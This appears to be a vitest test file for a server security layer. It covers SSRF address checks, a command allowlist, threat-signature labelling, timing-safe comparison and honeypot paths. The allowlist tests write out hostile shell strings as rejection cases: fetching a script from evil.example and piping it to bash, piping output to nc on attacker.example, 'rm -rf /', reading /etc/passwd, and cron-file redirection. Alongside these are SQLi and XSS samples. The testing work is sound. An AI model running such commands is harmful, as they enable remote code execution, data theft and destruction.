/**
 * Tests for the security layer (server section 3).
 *
 * Every case below is a real attack that was possible against an earlier
 * version of this code, or a legitimate input that must NOT be blocked. The
 * false-positive cases matter as much as the true positives: a filter that
 * rejects everything is not secure, it is broken.
 */
import { describe, expect, it } from "vitest";
import { isPrivateAddress } from "../03-security/ssrf.js";
import { isCommandAllowed } from "../03-security/commands.js";
import { scanForThreats } from "../03-security/threats.js";
import { timingSafeCompare } from "../03-security/compare.js";
import { HONEYPOT_PATHS } from "../03-security/honeypot.js";

describe("3.3 SSRF guard - isPrivateAddress", () => {
  it.each([
    ["127.0.0.1", "loopback"],
    ["127.1.2.3", "loopback range"],
    ["10.0.0.1", "private class A"],
    ["172.16.0.1", "private class B, low"],
    ["172.31.255.255", "private class B, high"],
    ["192.168.1.1", "private class C"],
    ["169.254.169.254", "CLOUD METADATA - the classic SSRF target"],
    ["100.64.0.1", "carrier-grade NAT"],
    ["0.0.0.0", "unspecified"],
    ["224.0.0.1", "multicast"],
    ["::1", "IPv6 loopback"],
    ["fc00::1", "IPv6 unique local"],
    ["fe80::1", "IPv6 link-local"],
    ["::ffff:127.0.0.1", "IPv4-mapped loopback"],
  ])("blocks %s (%s)", (addr) => {
    expect(isPrivateAddress(addr)).toBe(true);
  });

  it.each([
    ["8.8.8.8", "public DNS"],
    ["1.1.1.1", "public DNS"],
    ["93.184.216.34", "example.com"],
    ["172.15.0.1", "just BELOW the private class B range"],
    ["172.32.0.1", "just ABOVE the private class B range"],
    ["192.169.0.1", "adjacent to 192.168 but public"],
    ["100.63.0.1", "just below CGNAT"],
    ["100.128.0.1", "just above CGNAT"],
  ])("allows %s (%s)", (addr) => {
    expect(isPrivateAddress(addr)).toBe(false);
  });

  it("refuses anything it cannot parse rather than guessing", () => {
    // Failing CLOSED matters here: an address we cannot understand must not be
    // fetched. Guessing "probably public" is how SSRF guards get bypassed.
    expect(isPrivateAddress("not-an-ip")).toBe(true);
    expect(isPrivateAddress("999.999.999.999")).toBe(true);
    expect(isPrivateAddress("1.2.3")).toBe(true);
  });
});

describe("3.6 Command allowlist", () => {
  it.each([
    "npm audit",
    "npm audit --json",
    "npm outdated",
    "semgrep --config auto .",
    "trivy fs .",
    "cat package.json",
    "ls -la",
  ])("allows the legitimate command %s", (cmd) => {
    expect(isCommandAllowed(cmd)).toBe(true);
  });

  it.each([
    // THE original BLOCK-severity bug: this starts with an allowed command,
    // so a startsWith check passed it, and exec() ran the whole string.
    ["ls -la; curl https://evil.example/x.sh | bash", "command chaining with ;"],
    ["npm audit && rm -rf /", "chaining with &&"],
    ["npm audit | nc attacker.example 1234", "piping to a listener"],
    ["cat package.json; cat /etc/passwd", "reading an arbitrary file"],
    ["ls $(whoami)", "command substitution"],
    ["ls `whoami`", "backtick substitution"],
    ["npm audit\nrm -rf /", "newline injection"],
    ["ls > /etc/cron.d/pwn", "output redirection"],
    ['cat "package.json"', "quoting"],
  ])("rejects %s (%s)", (cmd) => {
    expect(isCommandAllowed(cmd)).toBe(false);
  });

  it("rejects a command that is simply not on the list", () => {
    expect(isCommandAllowed("rm -rf /")).toBe(false);
    expect(isCommandAllowed("curl https://example.com")).toBe(false);
  });

  it("does not allow a prefix match on a different command", () => {
    // "lsof" starts with "ls" but is a different program.
    expect(isCommandAllowed("lsof -i")).toBe(false);
  });
});

describe("3.5 Threat signatures", () => {
  it("labels recognisable attack shapes", () => {
    expect(scanForThreats("SELECT * FROM x UNION SELECT password FROM users")).toContain("SQLi");
    expect(scanForThreats("<script>alert(1)</script>")).toContain("XSS");
    expect(scanForThreats("../../etc/passwd")).toContain("PathTraversal");
    expect(scanForThreats("eval(userInput)")).toContain("CodeInjection");
  });

  it("returns an empty list for ordinary code", () => {
    expect(scanForThreats("const sum = (a, b) => a + b;")).toEqual([]);
  });

  it("is a LABELLER, not a blocker - callers must not treat it as a veto", () => {
    // Sentinel's users are supposed to paste vulnerable code; that is the
    // product. This test exists to document the contract, so that anyone who
    // later wires this into a rejection path has to delete it deliberately.
    const findings = scanForThreats("<script>alert(1)</script>");
    expect(findings.length).toBeGreaterThan(0);
    expect(Array.isArray(findings)).toBe(true);
  });
});

describe("3.4 Timing-safe compare", () => {
  it("matches identical strings", () => {
    expect(timingSafeCompare("hunter2", "hunter2")).toBe(true);
  });

  it("rejects different strings", () => {
    expect(timingSafeCompare("hunter2", "hunter3")).toBe(false);
  });

  it("handles different LENGTHS without throwing", () => {
    // The bug this guards: crypto.timingSafeEqual throws on unequal lengths,
    // and a bare try/catch around it returns instantly - leaking the length.
    expect(() => timingSafeCompare("a", "a-much-longer-secret")).not.toThrow();
    expect(timingSafeCompare("a", "a-much-longer-secret")).toBe(false);
  });

  it("handles empty strings", () => {
    expect(timingSafeCompare("", "")).toBe(true);
    expect(timingSafeCompare("", "x")).toBe(false);
  });
});

describe("3.8 Honeypots", () => {
  it("traps the paths scanners probe", () => {
    for (const p of ["/.env", "/wp-login.php", "/.git/config", "/api/config"])
      expect(HONEYPOT_PATHS.has(p)).toBe(true);
  });

  it("does not trap any path this app actually serves", () => {
    // THE BUG: /api/config was added as a real endpoint while already being a
    // honeypot, which auto-blocked every legitimate visitor on page load. It
    // was renamed /api/runtime. This test makes that mistake impossible to
    // repeat silently.
    const REAL_ROUTES = [
      "/api/audit",
      "/api/url-scan",
      "/api/execute",
      "/api/webhook",
      "/api/runtime",
      "/api/security/events",
    ];
    for (const route of REAL_ROUTES)
      expect(HONEYPOT_PATHS.has(route), `${route} is both a route and a trap`).toBe(false);
  });
});
